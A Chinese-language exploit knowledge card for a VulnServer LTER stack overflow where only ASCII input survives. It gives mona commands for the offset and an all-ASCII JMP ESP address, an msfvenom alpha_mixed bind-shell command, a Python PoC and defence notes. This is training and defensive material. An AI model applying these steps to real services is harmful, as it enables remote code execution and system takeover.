---
id: binary-pwn-stack-win32-ascii-charset-jmp-esp-alpha-mixed
title: Windows 32 位栈溢出字符集受限利用：mona -cp ascii 选全 ASCII JMP ESP + msfvenom alpha_mixed/BufferRegister=ESP 纯 ASCII shellcode
type: scenario
domain: binary
path: binary/pwn/stack
technique: win32-ascii-charset-restricted-stack-overflow
aliases:
- VulnServer LTER
- ASCII-only shellcode
- alpha_mixed 编码
- BufferRegister=ESP
- mona jmp -r esp -cp ascii
- 受限字符集栈溢出
- 坏字符单字节变换
tags:
- binary
- pwn
- windows
- stack-overflow
- badchars
- ascii-shellcode
- alpha-mixed
- jmp-esp
- exploit-dev
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V747
  verified_at: '2026-11-14T09:59:44+08:00'
  notes: 已对照原文与 img/01-09 逐图核对：mona findmsp 显示 EIP offset 2003、ESP 在 offset 2007（EIP+4）；坏字符表 dump 证实 >0x7F 字节减 0x7F（\x80→\x01、\xff→\x80）、\x7f 保留、\x00 作终止符；mona jmp -r esp -cp ascii -m essfunc.dll 结果为 0x62501203（ASLR/Rebase/SafeSEH 均 False）；msfvenom alpha_mixed BufferRegister=ESP 输出 710 字节；netstat 4444 LISTENING 与 nc 取得 vulnserver shell 截图与卡内验证描述一致。未验证点：未在本机复现 VulnServer 环境。全库惯例无 sources/source_url；原文（VulnServer）无显式受影响版本，未设 affected_versions。
---

## 一句话结论

当 32 位 Windows 服务的栈溢出输入经过单字节变换而只能用 ASCII 字符时（本例服务端把每个大于 0x7F 的字节减去 0x7F，NULL 截断），仍可完成利用：EIP 偏移处填一个 4 字节均为 ASCII 的 `JMP ESP` 地址（`mona jmp -r esp -cp ascii` 筛选），其后紧跟 `msfvenom -e x86/alpha_mixed BufferRegister=ESP` 生成的纯 ASCII shellcode，ESP 本就指向缓冲区，跳板落地即执行。

## 原理

- **栈布局**：发送 `LTER /.:/` + 3000 字节导致 EIP 被覆盖，`mona findmsp` 给出 EIP 偏移 2003、ESP 指向 EIP 之后 4 字节的缓冲区。把偏移处换成跳板地址、后面放 shellcode，即可借 `JMP ESP` 落到可控数据上——不需要知道栈的绝对地址。
- **坏字符不是「被删」而是「被变换」**：发送 `\x01`–`\xff` 全字节表后，内存中 `\x7f` 保持不变，`\x80` 变成 `\x01`、`\xff` 变成 `\x80`——即服务端对每个大于 0x7F 的字节做了 `b -= 0x7F` 的单字节变换（`\x00` 则作为字符串终止符截断）。因此可安全使用的输入字符集 = ASCII（0x01–0x7F）；所有二进制 gadget 地址与 shellcode 字节都必须落在该集合内。
- **全 ASCII 跳板**：`mona jmp -r esp -cp ascii -m essfunc.dll` 在模块中搜索 `jmp esp` 且地址 4 字节全部 ≤0x7F 的位置（本例 0x62501203，字节 `03 12 50 62` 均为 ASCII）；普通 gadget 地址含 0x80–0xFF 字节时会被变换破坏而不能用。
- **纯 ASCII shellcode**：`msfvenom -p windows/shell_bind_tcp EXITFUNC=thread -e x86/alpha_mixed -b "\x00" BufferRegister=ESP -f c`。alpha_mixed 编码器把任意机器码编码为字母数字字节，满足字符集限制；`BufferRegister=ESP` 让解码器以 ESP 为基准定位编码数据（`call $+5; pop` 类相对定位被编码器改写为从指定寄存器取地址），避免在 payload 中硬编码 shellcode 绝对地址——而绝对地址本身往往含不可用字节。
- **为什么能打通**：字符集限制只作用于「送进溢出点的字节」；alpha 编码后所有字节合法，服务端的减法变换不再破坏数据；`JMP ESP` 把执行流交给 ESP 指向的缓冲区（shellcode 起点紧邻 EIP 之后的第一个字节），解码器在栈上原地还原并执行原始 payload（本例 bind shell 监听 4444）。

## 触发条件

- 32 位 Windows 目标存在可控制 EIP 的栈溢出，且溢出字节经服务端变换后只剩 ASCII 可用（或程序自身只接受可见/字母数字字符）。
- DEP 关闭（栈可执行）或已有可执行栈的等价条件；模块未启用会破坏跳板的保护（本例 essfunc.dll 无 ASLR/SafeSEH）。
- 溢出后 ESP 指向攻击者可控缓冲区（或可用其它寄存器/跳板接力）。
- 目标模块中存在 4 字节全 ASCII 的 `JMP ESP`（或等价跳板）。

## 利用步骤

1. **定位偏移**：`!mona pc 3000` 生成唯一串发送，崩溃后 `!mona findmsp` 读取 EIP 偏移（本例 2003）与 ESP 指向（EIP 后第 4 字节起）。
2. **确定坏字符**：发送 `\x01`–`\xff` 字节表（`\x00` 除外），对比内存 dump 找出被变换/截断的字节，归纳变换规则（本例 >0x7F 减 0x7F）。
3. **选跳板**：`!mona jmp -r esp -cp ascii -m <模块名>`，取 4 字节全 ASCII 的 `JMP ESP` 地址。
4. **生成 shellcode**：`msfvenom ... -e x86/alpha_mixed -b "\x00" BufferRegister=ESP -f c`，确认 payload 只含允许字符。
5. **组装发送**：`"A"*2003 + p32(jmp_esp) + shellcode + "C"*填充`，发送 `"LTER /.:/" + buffer`；shellcode 在目标机监听端口，`nc` 连接获得 shell。

## PoC

```python
import socket
host, port = "192.168.1.129", 9999
jmp_esp = b"\x03\x12\x50\x62"          # 0x62501203, essfunc.dll, 全 ASCII
shellcode = b""                        # msfvenom -p windows/shell_bind_tcp EXITFUNC=thread -e x86/alpha_mixed -b "\x00" BufferRegister=ESP -f python
buffer  = b"A" * 2003 + jmp_esp + shellcode
buffer += b"C" * (3000 - len(buffer))
s = socket.socket(); s.connect((host, port)); s.recv(1024)
s.send(b"LTER /.:/" + buffer); s.recv(1024); s.close()
```

验证：目标机 `netstat -an` 出现 4444 端口 LISTENING，`nc <target> 4444` 得到 `C:\...\vulnserver>` 命令提示符。

## 变体与关联

- 同平台 ASLR 部分覆盖 / jmp eax 接力见 `binary-pwn-stack-win32-aslr-partial-overwrite-jmp-eax`；本卡核心是字符集受限而非 ASLR。
- 32 位 Linux 上受限字符（`0x30/0x31/0x0a`）溢出 + 堆喷见 `binary-pwn-stack-restricted-char-overflow-heap-spray-pivot-32bit`。
- 仅可见字符 shellcode 的手工构造技巧见 `binary-pwn-sandbox-escape-visible-shellcode-manual-construction-tricks`；alpha_mixed 是自动化编码器路线。
- 若目标只过滤个别坏字符而不做变换，可直接使用 `-b "\x00\x0a..."` 过滤编码（如 shikata_ga_nai/alpha 系列），思路相同。

## 检测与防御

- 编译期开启 GS/ASLR/DEP/SafeSEH 全保护，消除直接 `JMP ESP` 跳板与可执行栈。
- 输入侧按协议白名单校验命令参数，拒绝非预期字符与超长字段（本例 3000 字节远超命令长度）；服务端避免对用户数据做单字节变换式「清洗」（变换规则可被逆向归纳）。
- 检测：进程崩溃前收到超长 `LTER /.:/` 类命令、EIP 指向模块中 `jmp esp`、栈上出现 alpha 编码特征的长字母数字串并派生 bind shell 监听端口。
